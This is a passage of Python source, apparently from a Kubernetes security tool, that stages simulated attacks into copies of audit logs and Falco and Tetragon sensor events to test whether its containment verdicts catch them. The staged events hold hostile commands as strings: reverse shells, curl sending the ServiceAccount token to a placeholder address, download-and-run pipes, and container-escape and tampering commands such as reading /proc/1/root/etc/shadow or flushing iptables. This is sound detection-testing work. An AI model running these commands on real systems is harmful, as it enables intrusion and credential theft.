"""`kube-noob drill`: the attacks this verifier claims to catch, staged on the user's own evidence (G543).

A containment verdict is only as good as the readers behind it, and a reader is only known to work on the evidence it
was tested with. A drill takes the evidence the user gives `posture contain` -- the manifests, the audit log, the
sensor events -- picks one pod the review reads contained, writes one attack into a copy of that evidence, and runs
the same assessment again. The attack is caught when the pod's verdict is no longer contained (or, for an attack on a
reader, when the reader refuses the line and says so); it is missed when the review still reads the pod contained.

What holds it up:

- Nothing is run anywhere and nothing is written: every drill is a copy of the inputs, in memory, assessed offline.
  The user's files are read once and never changed.
- A drill that cannot be staged on this evidence -- no audit log, no sensor file, no exported Pod with a status --
  is ``not-staged`` with the reason and what to export, never counted as caught.
- Only a pod the baseline reads contained is a target: an attack on a pod that is already not contained shows
  nothing. With none, no drill is staged and the run exits 5.
- A miss names the evidence that would have caught it, so the answer to a miss is an export, not a guess.
- Exit codes: 0 every staged drill was caught; 1 at least one was missed (a verdict reached, and not a pass); 5 no
  drill could be staged (no verdict reached).
"""

from __future__ import annotations

import copy
import json
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from typing import Any

from kube_noob.attack_paths import _get, _name, _ns
from kube_noob.containment import assess, auditpolicy, runtime, sensors
from kube_noob.containment.profile import Profile
from kube_noob.sanitize import loads_bounded

SCHEMA = "kube-noob/drill v1"
#: The address every drill uses for the attacker: TEST-NET-3 (RFC 5737), which no cluster routes.
ATTACKER = "203.0.113.66"
#: Who the drills' own audit events say acted: a name no real principal carries.
INTRUDER = "system:serviceaccount:kube-noob-drill:intruder"
CAUGHT, MISSED, NOT_STAGED = "caught", "missed", "not-staged"


@dataclass
class Inputs:
    """One copy of everything a review reads: what each drill changes."""

    docs: list[dict[str, Any]]
    audit: list[str] | None
    sensor: list[str] | None
    since: str | None
    #: The audit policy that wrote the log and the canary nonce, as `posture contain` is given them (G544): the
    #: baseline is the review's own, and a drill the policy would not write is not staged.
    policy: str | None = None
    canary: str | None = None


@dataclass
class Target:
    ref: str
    pod: dict[str, Any]

    @property
    def ns(self) -> str:
        return _ns(self.pod)

    @property
    def name(self) -> str:
        return _name(self.pod)


@dataclass(frozen=True)
class Drill:
    id: str
    attack: str
    #: What in kube-noob catches it, by its guidance row.
    defence: str
    #: Which evidence the drill writes into: "audit-log" or "sensor-events".
    needs: str
    #: What to export when it is missed.
    advice: str
    stage: Callable[[Inputs, Target, str], str]
    #: Whether the attack was caught: (baseline report, drilled report, target) -> (caught, what was seen).
    judge: Callable[[dict[str, Any], dict[str, Any], Target], tuple[bool, str]]
    #: The request the attack is written as, (probe, verb): a policy that would not write it would never put it in the
    #: log, so the drill is not staged (G544).
    written_as: tuple[auditpolicy.Probe, str] | None = None


@dataclass
class Result:
    drill: Drill
    result: str
    detail: str
    verdict_after: str = ""

    def as_dict(self) -> dict[str, Any]:
        out = {
            "id": self.drill.id,
            "attack": self.drill.attack,
            "defence": self.drill.defence,
            "needs": self.drill.needs,
            "result": self.result,
            "detail": self.detail,
        }
        if self.verdict_after:
            out["verdictAfter"] = self.verdict_after
        if self.result == MISSED:
            out["advice"] = self.drill.advice
        return out


@dataclass
class Report:
    target: str = ""
    baseline: str = ""
    results: list[Result] = field(default_factory=list)
    why_none: str = ""

    @property
    def exit_code(self) -> int:
        staged = [r for r in self.results if r.result != NOT_STAGED]
        if not staged:
            return 5
        return 1 if any(r.result == MISSED for r in staged) else 0

    def as_dict(self) -> dict[str, Any]:
        counts = {k: sum(r.result == k for r in self.results) for k in (CAUGHT, MISSED, NOT_STAGED)}
        out: dict[str, Any] = {
            "schema": SCHEMA,
            "target": self.target,
            "baseline": self.baseline,
            "drills": [r.as_dict() for r in self.results],
            "summary": {"caught": counts[CAUGHT], "missed": counts[MISSED], "notStaged": counts[NOT_STAGED]},
            "note": (
                "each drill wrote one attack into a copy of the evidence given and assessed it again; nothing was run "
                "and no file was changed"
            ),
            "exitCode": self.exit_code,
        }
        if self.why_none:
            out["whyNone"] = self.why_none
        return out


# -- the attacks ------------------------------------------------------------------------------------------------------


def _event(ts: str, audit_id: str, user: dict[str, Any], obj: dict[str, Any], **over: Any) -> dict[str, Any]:
    return {
        "kind": "Event",
        "apiVersion": "audit.k8s.io/v1",
        "level": "Metadata",
        "auditID": f"kube-noob-drill-{audit_id}",
        "stage": "ResponseComplete",
        "verb": "create",
        "user": user,
        "sourceIPs": [ATTACKER],
        "objectRef": obj,
        "responseStatus": {"code": 201},
        "requestReceivedTimestamp": ts,
        "stageTimestamp": ts,
        **over,
    }


def _exec(t: Target, ts: str) -> dict[str, Any]:
    obj = {"resource": "pods", "namespace": t.ns, "name": t.name, "subresource": "exec", "apiVersion": "v1"}
    return _event(ts, "exec", {"username": INTRUDER}, obj, responseStatus={"code": 101})


def _twice(doc: dict[str, Any], key: str, value: Any) -> str:
    """``doc`` as one JSON line with ``key`` given a second time: json.loads would keep ``value``."""
    return json.dumps(doc)[:-1] + f", {json.dumps(key)}: {json.dumps(value)}}}"


def _token_use(t: Target, ts: str) -> dict[str, Any]:
    account = _get(t.pod, "spec", "serviceAccountName") or _get(t.pod, "spec", "serviceAccount") or "default"
    user = {
        "username": f"system:serviceaccount:{t.ns}:{account}",
        "extra": {
            "authentication.kubernetes.io/pod-name": [t.name],
            "authentication.kubernetes.io/pod-uid": [str(_get(t.pod, "metadata", "uid") or "")],
        },
    }
    obj = {"resource": "configmaps", "namespace": t.ns, "name": "kube-noob-drill"}
    return _event(ts, "token", user, obj, verb="get", responseStatus={"code": 200})


def _forge(inputs: Inputs, t: Target) -> None:
    """The export after a `pods/status` patch: the pod's address is the attacker's."""
    for doc in inputs.docs:
        if doc is t.pod:
            status = doc.setdefault("status", {})
            status["podIP"] = ATTACKER
            status["podIPs"] = [{"ip": ATTACKER}]


def _needs_audit(inputs: Inputs) -> str:
    return "" if inputs.audit is not None else "no audit log was given (--audit-log)"


def _needs_sensor(inputs: Inputs) -> str:
    return "" if inputs.sensor is not None else "no sensor events were given (--sensor-events)"


def _needs_status(t: Target) -> str:
    status = t.pod.get("status")
    if not isinstance(status, dict) or not (status.get("podIP") or status.get("podIPs")):
        return f"pod {t.ns}/{t.name} was exported without its status, so there is no address to forge"
    return ""


def _stage_exec(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_audit(inputs)
    if not why and inputs.audit is not None:
        inputs.audit.append(json.dumps(_exec(t, ts)))
    return why


def _stage_exec_twice(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_audit(inputs)
    if not why and inputs.audit is not None:
        harmless = {"resource": "configmaps", "namespace": t.ns, "name": "kube-noob-drill"}
        inputs.audit.append(_twice(_exec(t, ts), "objectRef", harmless))
    return why


def _stage_token(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_audit(inputs) or _needs_status(t)
    if not why and inputs.audit is not None:
        inputs.audit.append(json.dumps(_token_use(t, ts)))
    return why


def _stage_forged(inputs: Inputs, t: Target, ts: str) -> str:
    why = _stage_token(inputs, t, ts)
    if not why:
        _forge(inputs, t)
    return why


def _stage_forged_logged(inputs: Inputs, t: Target, ts: str) -> str:
    why = _stage_forged(inputs, t, ts)
    if not why and inputs.audit is not None:
        obj = {"resource": "pods", "namespace": t.ns, "name": t.name, "subresource": "status", "apiVersion": "v1"}
        patch = _event(ts, "status", {"username": INTRUDER}, obj, verb="patch", responseStatus={"code": 200})
        inputs.audit.append(json.dumps(patch))
    return why


def _falco(t: Target, ts: str, priority: str = "Critical") -> dict[str, Any]:
    return {
        "output": f"{priority} Terminal shell in container (kube-noob drill)",
        "priority": priority,
        "rule": "Terminal shell in container",
        "source": "syscall",
        "time": ts.removesuffix("Z") + ".000000000Z",
        "hostname": str(_get(t.pod, "spec", "nodeName") or "kube-noob-drill"),
        "output_fields": {
            "k8s.ns.name": t.ns,
            "k8s.pod.name": t.name,
            "container.id": "kubenoobdril",
            "proc.cmdline": "sh -i",
        },
    }


def _needs_falco(inputs: Inputs) -> str:
    """A Falco drill only where Falco runs: a record written into a Tetragon-only file proves nothing about it."""
    why = _needs_sensor(inputs)
    if why or inputs.sensor is None:
        return why
    if not sensors.read(list(inputs.sensor)).seen.get("falco"):
        return "the sensor file holds no Falco record: a Falco alert would be one this cluster's sensors never write"
    return ""


def _stage_tamper(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_audit(inputs)
    if not why and inputs.audit is not None:
        obj = {"resource": "daemonsets", "apiGroup": "apps", "namespace": "falco", "name": "falco", "apiVersion": "v1"}
        inputs.audit.append(
            json.dumps(_event(ts, "tamper", {"username": INTRUDER}, obj, verb="delete", responseStatus={"code": 200}))
        )
    return why


def _stage_unbound(inputs: Inputs, t: Target, ts: str) -> str:
    """A request with the pod's ServiceAccount token that names no pod (a legacy Secret token), from the attacker's
    address (G549)."""
    why = _needs_audit(inputs)
    if not why and inputs.audit is not None:
        spec = _get(t.pod, "spec") or {}
        sa = str(spec.get("serviceAccountName") or spec.get("serviceAccount") or "default")
        user = {"username": f"system:serviceaccount:{t.ns}:{sa}", "groups": ["system:serviceaccounts"]}
        obj = {"resource": "secrets", "namespace": t.ns, "apiVersion": "v1"}
        inputs.audit.append(json.dumps(_event(ts, "unbound", user, obj, verb="list", responseStatus={"code": 200})))
    return why


#: How long a stretch of the log the deleting drill removes: 19 renewals of a node's 10 s Lease, the most the rule
#: before G550 let through on a quiet cluster.
DELETED_SECONDS = 190


def _stage_deleted(inputs: Inputs, t: Target, ts: str) -> str:
    """Every audit line written in the ``DELETED_SECONDS`` from ``ts``, deleted: what an intruder who can write the
    log, or a pipeline that drops, leaves behind (G550). Staged only on a log with a rhythm to judge a silence by."""
    why = _needs_audit(inputs)
    if why or inputs.audit is None:
        return why
    log = runtime.read(list(inputs.audit), since=inputs.since)
    if all(sp.threshold is None for sp in log.spans):
        return (
            "the audit log has no rhythm to judge a silence by (too few events, or one file sparser than one every "
            f"{runtime.RHYTHM_CEILING:g} s): give a whole file, with the nodes' Lease renewals in it"
        )
    start = runtime.parse_time(ts)
    if start is None:
        return "the drill's own time does not parse"
    end = start + timedelta(seconds=DELETED_SECONDS)
    kept = []
    for line in inputs.audit:
        try:
            at = runtime.parse_time(str(loads_bounded(line).get("stageTimestamp") or ""))
        except (ValueError, AttributeError, RecursionError):
            at = None
        if at is None or not start <= at <= end:
            kept.append(line)
    if len(kept) == len(inputs.audit):
        return f"the audit log holds no event in the {DELETED_SECONDS} s from {ts} to delete"
    inputs.audit[:] = kept
    return ""


def _holed(base: dict[str, Any], after: dict[str, Any], t: Target) -> tuple[bool, str]:
    """Caught when the report names the deleted stretch as a hole it did not name before and does not read contained.
    A hole is the whole log's (G528): it takes the report's verdict away, not one pod's."""

    def named(report: dict[str, Any]) -> list[str]:
        return [str(r) for r in (report.get("runtime") or {}).get("reasons", []) if "holds no event between" in str(r)]

    new = [r for r in named(after) if r not in named(base)]
    verdict = str(after.get("verdict", "(no verdict)"))
    if verdict == "contained" or not new:
        return False, f"the report reads {verdict}, and names no new hole in the audit log"
    return True, f"the report reads {verdict}: {new[0]}"


EARLY_BINDING = "kube-noob-drill-early"


def _stage_early(inputs: Inputs, t: Target, ts: str) -> str:
    """A ClusterRoleBinding created 30 s before `--collected-at` that the input does not hold: an export read earlier
    than it says, or a skewed clock (G548). Its time is the collection's, not the other drills' ``ts``."""
    why = _needs_audit(inputs)
    since = runtime.parse_time(inputs.since) if inputs.since else None
    if not why and since is None:
        why = "nothing says when the input was collected (`--collected-at`): no write can be dated before it"
    if not why and since is not None and inputs.audit is not None:
        at = (since - timedelta(seconds=30)).astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        obj = {"resource": "clusterrolebindings", "apiGroup": "rbac.authorization.k8s.io", "name": EARLY_BINDING}
        inputs.audit.append(json.dumps(_event(at, "early", {"username": INTRUDER}, obj)))
    return why


def _stage_falco(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_falco(inputs)
    if not why and inputs.sensor is not None:
        inputs.sensor.append(json.dumps(_falco(t, ts)))
    return why


RENAMED_RULE = "kube-noob drill: interactive session"


def _stage_runtime_exec(inputs: Inputs, t: Target, ts: str) -> str:
    """`crictl exec` into the pod's first container, run on its node: a host process Falco sees, with the container's
    ID in its arguments (G559). Staged only where the pod's status gives a container ID and the node."""
    why = _needs_falco(inputs)
    if why or inputs.sensor is None:
        return why
    statuses = _get(t.pod, "status", "containerStatuses") or []
    ids = [s.get("containerID") for s in statuses if isinstance(s, dict) and "://" in str(s.get("containerID") or "")]
    node = str(_get(t.pod, "spec", "nodeName") or "")
    if not ids or not node:
        return "the pod's status gives no container ID, or its spec no node: nothing would name the container"
    cid = str(ids[0]).split("://", 1)[1][:13]
    event = {
        "output": "Notice kube-noob drill: host process",
        "priority": "Notice",
        "rule": "kube-noob drill: host process",
        "source": "syscall",
        "time": ts,
        "hostname": node,
        "output_fields": {
            "container.id": "host",
            "evt.type": "execve",
            "proc.name": "crictl",
            "proc.exepath": "/usr/bin/crictl",
            "proc.cmdline": f"crictl exec -it {cid} sh",
        },
    }
    inputs.sensor.append(json.dumps(event))
    return ""


def _stage_renamed(inputs: Inputs, t: Target, ts: str) -> str:
    """Falco's "Terminal shell in container" under a name of the operator's own, at Notice as Falco ships it: only
    its output fields say what it is (G551)."""
    why = _needs_falco(inputs)
    if not why and inputs.sensor is not None:
        event = _falco(t, ts, priority="Notice")
        event["rule"] = RENAMED_RULE
        event["output"] = f"Notice {RENAMED_RULE}"
        event["output_fields"] |= {
            "evt.type": "execve",
            "proc.name": "bash",
            "proc.exepath": "/bin/bash",
            "proc.tty": 34816,
        }
        inputs.sensor.append(json.dumps(event))
    return why


def _stage_falco_twice(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_falco(inputs)
    if not why and inputs.sensor is not None:
        inputs.sensor.append(_twice(_falco(t, ts), "priority", "Debug"))
    return why


SHADOW = "kube-noob-drill-shadow"


def _shadow_exec(t: Target, ts: str) -> dict[str, Any]:
    """A Tetragon process_exec of a shell in the pod, from a container its spec does not name: one started beside the
    pod through the CRI, which the API server never sees (G547)."""
    return {
        "process_exec": {
            "process": {
                "binary": "/bin/sh",
                "arguments": "-i",
                "start_time": ts,
                "pod": {
                    "namespace": t.ns,
                    "name": t.name,
                    "container": {"name": SHADOW, "image": {"id": "", "name": "kube-noob-drill.invalid/shadow:1"}},
                },
            },
            "parent": {"binary": "/usr/bin/containerd-shim-runc-v2"},
        },
        "node_name": str(_get(t.pod, "spec", "nodeName") or "kube-noob-drill"),
        "time": ts,
    }


def _needs_tetragon(inputs: Inputs) -> str:
    """A Tetragon drill only where Tetragon runs, as for Falco (G544)."""
    why = _needs_sensor(inputs)
    if why or inputs.sensor is None:
        return why
    if not sensors.read(list(inputs.sensor)).seen.get("tetragon"):
        return (
            "the sensor file holds no Tetragon record: a process_exec would be one this cluster's sensors never write"
        )
    return ""


def _stage_shadow(inputs: Inputs, t: Target, ts: str) -> str:
    why = _needs_tetragon(inputs)
    if not why and inputs.sensor is not None:
        inputs.sensor.append(json.dumps(_shadow_exec(t, ts)))
    return why


STDIO_RULE = "kube-noob drill: stream copy"
METADATA_RULE = "kube-noob drill: link local"


def _stage_fields(inputs: Inputs, t: Target, ts: str, rule: str, fields: dict[str, Any]) -> str:
    """A Falco rule of the operator's own at Notice, whose output fields are the stock rule's (G570)."""
    why = _needs_falco(inputs)
    if not why and inputs.sensor is not None:
        event = _falco(t, ts, priority="Notice")
        event["rule"] = rule
        event["output"] = f"Notice {rule}"
        event["output_fields"] |= fields
        inputs.sensor.append(json.dumps(event))
    return why


def _stage_stdio(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_fields(
        inputs,
        t,
        ts,
        STDIO_RULE,
        {"evt.type": "dup", "fd.type": "ipv4", "evt.rawres": 1, "proc.tty": 0},
    )


def _stage_metadata(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_fields(inputs, t, ts, METADATA_RULE, {"evt.type": "connect", "fd.sip": "169.254.169.254"})


def _stage_dev_tcp(inputs: Inputs, t: Target, ts: str) -> str:
    """A shell in the pod's own container whose arguments redirect through ``/dev/tcp`` (G570)."""
    why = _needs_tetragon(inputs)
    containers = _get(t.pod, "spec", "containers") or []
    name = str(containers[0].get("name") or "") if containers and isinstance(containers[0], dict) else ""
    if not why and not name:
        why = "the pod spec names no container to run the shell in"
    if not why and inputs.sensor is not None:
        body = _shadow_exec(t, ts)
        process = body["process_exec"]["process"]
        process["binary"] = "/bin/bash"
        process["arguments"] = "-c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'"
        process["pod"]["container"]["name"] = name
        inputs.sensor.append(json.dumps(body))
    return why


NC_RULE = "kube-noob drill: netcat"
INIT_NAME = "kube-noob-drill-init"


def _stage_nc(inputs: Inputs, t: Target, ts: str) -> str:
    """``nc -e /bin/sh`` under a Falco rule of the operator's own, at Notice (G571)."""
    return _stage_fields(
        inputs,
        t,
        ts,
        NC_RULE,
        {
            "evt.type": "execve",
            "proc.name": "nc",
            "proc.exepath": "/usr/bin/nc",
            "proc.tty": 0,
            "proc.cmdline": "nc -e /bin/sh 203.0.113.5 4444",
        },
    )


def _stage_shape(inputs: Inputs, t: Target, ts: str, rule: str, name: str, exe: str, cmdline: str) -> str:
    """One exec under a Falco rule of the operator's own, at Notice, read by its command line (G573-G578)."""
    return _stage_fields(
        inputs,
        t,
        ts,
        rule,
        {"evt.type": "execve", "proc.name": name, "proc.exepath": exe, "proc.tty": 0, "proc.cmdline": cmdline},
    )


def _stage_busybox(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: busybox", "busybox", "/bin/busybox", "busybox nc -e /bin/sh 203.0.113.5 4444"
    )


def _stage_python(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: python",
        "python3",
        "/usr/bin/python3",
        "python3 -c 'import os; os.system(\"/bin/sh\")'",
    )


def _stage_nsenter(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: nsenter", "nsenter", "/usr/bin/nsenter", "nsenter -t 1 -m -u -i -n /bin/bash"
    )


def _stage_ssh(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: ssh", "ssh", "/usr/bin/ssh", "ssh -R 4444:127.0.0.1:22 user@203.0.113.5"
    )


def _stage_pipe(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: pipe",
        "sh",
        "/bin/sh",
        "sh -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4444'",
    )


def _stage_kubectl(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: kubectl", "kubectl", "/usr/bin/kubectl", "kubectl exec -n shop web -- sh"
    )


def _stage_token_line(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: token",
        "curl",
        "/usr/bin/curl",
        "curl --data-binary @/var/run/secrets/kubernetes.io/serviceaccount/token https://203.0.113.5/",
    )


def _stage_decode(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: decode",
        "sh",
        "/bin/sh",
        "sh -c 'echo aGVsbG8= | base64 -d | sh'",
    )


def _stage_fetch(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: fetch", "sh", "/bin/sh", "sh -c 'curl -fsSL https://203.0.113.5/a.sh | sh'"
    )


def _stage_xxd(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: xxd", "sh", "/bin/sh", "sh -c 'xxd -r -p /tmp/p | sh'")


def _stage_mount(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: mount", "mount", "/bin/mount", "mount -t proc proc /host/proc")


def _stage_modprobe(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: modprobe", "modprobe", "/sbin/modprobe", "modprobe overlay")


def _stage_dd(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: dd", "dd", "/bin/dd", "dd if=/dev/sda of=/tmp/disk bs=1M")


def _stage_preload(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: preload", "sh", "/bin/sh", "sh -c 'echo x >> /etc/ld.so.preload'"
    )


def _stage_unshare(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: unshare", "unshare", "/usr/bin/unshare", "unshare -m /bin/sh")


def _stage_chroot(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: chroot", "chroot", "/usr/sbin/chroot", "chroot /host /bin/sh")


def _stage_flush(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: flush", "iptables", "/usr/sbin/iptables", "iptables -F")


def _stage_setuid(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: setuid", "chmod", "/bin/chmod", "chmod 4755 /bin/sh")


def _stage_pivot(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: pivot", "pivot_root", "/usr/sbin/pivot_root", "pivot_root /new /old"
    )


def _stage_priv(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs, t, ts, "kube-noob drill: priv", "setpriv", "/usr/bin/setpriv", "setpriv --reuid=0 /bin/sh"
    )


def _stage_sysctl(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: sysctl",
        "sysctl",
        "/usr/sbin/sysctl",
        "sysctl -w kernel.modprobe=/tmp/pwn",
    )


def _stage_proc1(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: proc1", "cat", "/bin/cat", "cat /proc/1/root/etc/shadow")


def _stage_kexec(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(inputs, t, ts, "kube-noob drill: kexec", "kexec", "/usr/sbin/kexec", "kexec -l /boot/vmlinuz")


def _stage_bpf(inputs: Inputs, t: Target, ts: str) -> str:
    return _stage_shape(
        inputs,
        t,
        ts,
        "kube-noob drill: bpf",
        "bpftool",
        "/usr/sbin/bpftool",
        "bpftool prog load /tmp/x.o /sys/fs/bpf/x",
    )


def _stage_init_late(inputs: Inputs, t: Target, ts: str) -> str:
    """An exec in an init container the kubelet says had terminated a minute earlier (G572)."""
    why = _needs_tetragon(inputs)
    if why or inputs.sensor is None:
        return why
    spec = t.pod.setdefault("spec", {})
    if not isinstance(spec, dict):
        return "the pod spec is not an object"
    inits = spec.setdefault("initContainers", [])
    if isinstance(inits, list) and not any(isinstance(c, dict) and c.get("name") == INIT_NAME for c in inits):
        inits.append({"name": INIT_NAME, "image": "example.invalid/drill:1"})
    status = t.pod.setdefault("status", {})
    if not isinstance(status, dict):
        return "the pod status is not an object"
    statuses = status.setdefault("initContainerStatuses", [])
    when = runtime.parse_time(ts)
    finished = (when - timedelta(seconds=60)).astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
    if isinstance(statuses, list):
        statuses.append({"name": INIT_NAME, "state": {"terminated": {"exitCode": 0, "finishedAt": finished}}})
    body = _shadow_exec(t, ts)
    process = body["process_exec"]["process"]
    process["binary"] = "/bin/true"
    process["arguments"] = ""
    process["pod"]["container"]["name"] = INIT_NAME
    inputs.sensor.append(json.dumps(body))
    return ""


def _workload(report: dict[str, Any], ref: str) -> dict[str, Any]:
    return next((w for w in report.get("workloads", []) if w.get("workload") == ref), {})


def _because(expect: str) -> Callable[[dict[str, Any], dict[str, Any], Target], tuple[bool, str]]:
    """Caught only when the attacked pod no longer reads contained for the reason this drill staged (G544): any other
    reason the copy picked up is not the attack being caught."""

    def judge(base: dict[str, Any], after: dict[str, Any], t: Target) -> tuple[bool, str]:
        found = _workload(after, t.ref)
        verdict = str(found.get("verdict", "(not in the report)"))
        if verdict == "contained":
            return False, f"{t.ref} still reads contained"
        reasons = [str(r) for r in found.get("reasons", [])]
        mine = [r for r in reasons if expect in r]
        if not mine:
            return False, f"{t.ref} reads {verdict}, but not because of the attack staged (no reason names {expect!r})"
        return True, f"{t.ref} reads {verdict}: {mine[0]}"

    return judge


def _tamper_seen(base: dict[str, Any], after: dict[str, Any], t: Target) -> tuple[bool, str]:
    before = len((base.get("runtime") or {}).get("tamper") or [])
    found = (after.get("runtime") or {}).get("tamper") or []
    if len(found) > before and after.get("verdict") != "contained":
        last = found[-1]
        return True, f"read back: {last.get('what')} by {last.get('by')}, and the report reads {after.get('verdict')}"
    return False, "the change to the sensor was not read back from the audit log"


def _section_count(section: str, key: str) -> Callable[[dict[str, Any], dict[str, Any], Target], tuple[bool, str]]:
    def judge(base: dict[str, Any], after: dict[str, Any], t: Target) -> tuple[bool, str]:
        before = int((base.get(section) or {}).get(key) or 0)
        now = int((after.get(section) or {}).get(key) or 0)
        unread = int((after.get(section) or {}).get("unread") or 0) > int((base.get(section) or {}).get("unread") or 0)
        if now > before and unread:
            return True, f"the line was refused and named: {section}.{key} {before} -> {now}, and the source is unread"
        return False, f"the line was read as one copy of its repeated key ({section}.{key} stayed {before})"

    return judge


#: The request each audit drill writes, as the audit policy is asked about it.
_EXEC = (auditpolicy.Probe("a command run in a pod (pods/exec)", ("create",), "", "pods/exec"), "create")
_ACCOUNT = (
    auditpolicy.Probe("a ConfigMap read with a ServiceAccount's token", ("get",), "", "configmaps", by_account=True),
    "get",
)
_DAEMONSET = (auditpolicy.Probe("a DaemonSet deleted", ("delete",), "apps", "daemonsets"), "delete")
_BINDING = (
    auditpolicy.Probe(
        "a ClusterRoleBinding created",
        ("create",),
        "rbac.authorization.k8s.io",
        "clusterrolebindings",
        namespaced=False,
    ),
    "create",
)

DRILLS: tuple[Drill, ...] = (
    Drill(
        "exec-into-pod",
        "a command run in the pod through the API server (kubectl exec)",
        "G478, G536",
        "audit-log",
        "give the API server's audit log with exec, attach and port-forward logged at Metadata or above",
        _stage_exec,
        _because("ran a command in it"),
        _EXEC,
    ),
    Drill(
        "token-away",
        "the pod's ServiceAccount token used from an address that is neither the pod's nor its node's",
        "G487, G509",
        "audit-log",
        "export the Pods with their status, and log requests with their sourceIPs",
        _stage_token,
        _because("token"),
        _ACCOUNT,
    ),
    Drill(
        "forged-pod-address",
        "the token used from the attacker's address after a pods/status patch wrote that address into the export "
        "(the patch itself not in the log)",
        "G542",
        "audit-log",
        "export the Nodes with the Pods (spec.podCIDR, or OpenShift's k8s.ovn.org/node-subnets), or give Hubble "
        "flows that name the pod",
        _stage_forged,
        _because("token"),
        _ACCOUNT,
    ),
    Drill(
        "forged-pod-address-logged",
        "the same forged address, with the pods/status patch in the audit log",
        "G542",
        "audit-log",
        "log pods/status writes (update, patch) at Metadata or above",
        _stage_forged_logged,
        _because("token"),
        _ACCOUNT,
    ),
    Drill(
        "duplicate-key-audit",
        "an exec into the pod smuggled in an audit event whose objectRef is given twice, the last copy harmless",
        "G542",
        "audit-log",
        "upgrade kube-noob: this version reads one copy of a repeated key",
        _stage_exec_twice,
        _section_count("runtime", "duplicated"),
        _EXEC,
    ),
    Drill(
        "falco-shell",
        "a Critical Falco alert for a shell in the pod",
        "G493, G508",
        "sensor-events",
        "give Falco's JSON output for the pod's node, with k8s.ns.name and k8s.pod.name in output_fields",
        _stage_falco,
        _because("falco rule"),
    ),
    Drill(
        "runtime-cli-exec",
        "`crictl exec` into the pod's container, run on its node through the container runtime, past the API server",
        "G559",
        "sensor-events",
        "give Falco's output for host processes, and the Pods with their status (container IDs and node)",
        _stage_runtime_exec,
        _because("crictl exec"),
    ),
    Drill(
        "renamed-shell-rule",
        "Falco's terminal-shell rule copied under the operator's own name, at Notice, firing for a shell in the pod",
        "G551",
        "sensor-events",
        "give Falco's JSON output with the rule's output fields (evt.type, proc.name, proc.tty, container.id)",
        _stage_renamed,
        _because(RENAMED_RULE),
    ),
    Drill(
        "duplicate-key-sensor",
        "the same Falco alert with its priority given twice, the last copy Debug",
        "G542",
        "sensor-events",
        "upgrade kube-noob: this version reads one copy of a repeated key",
        _stage_falco_twice,
        _section_count("sensors", "duplicated"),
    ),
    Drill(
        "sensor-tampered",
        "the Falco DaemonSet deleted through the API server, to blind the sensor before acting",
        "G544",
        "audit-log",
        "log DaemonSet writes at Metadata or above, and export the sensor DaemonSets with the manifests",
        _stage_tamper,
        _tamper_seen,
        _DAEMONSET,
    ),
    Drill(
        "audit-lines-deleted",
        f"every audit log line in {DELETED_SECONDS} seconds deleted, as many as 19 renewals of a node's Lease",
        "G550",
        "audit-log",
        "give whole audit log files, with the nodes' Lease renewals in them",
        _stage_deleted,
        _holed,
    ),
    Drill(
        "unbound-token",
        "the pod's service account used from elsewhere with a token bound to no pod (a legacy Secret token)",
        "G549",
        "audit-log",
        "give the API server's audit log with each request's source address, and the Pods with their status",
        _stage_unbound,
        _because("bound to no pod"),
    ),
    Drill(
        "write-before-collection",
        "a ClusterRoleBinding created 30 seconds before the input was collected, which the input does not hold",
        "G548",
        "audit-log",
        "give the API server's audit log from before `--collected-at`, with RBAC writes logged",
        _stage_early,
        _because(EARLY_BINDING),
        _BINDING,
    ),
    Drill(
        "shadow-container",
        "a shell run in the pod from a container its spec does not name, started through the container runtime "
        "beside the pod",
        "G547",
        "sensor-events",
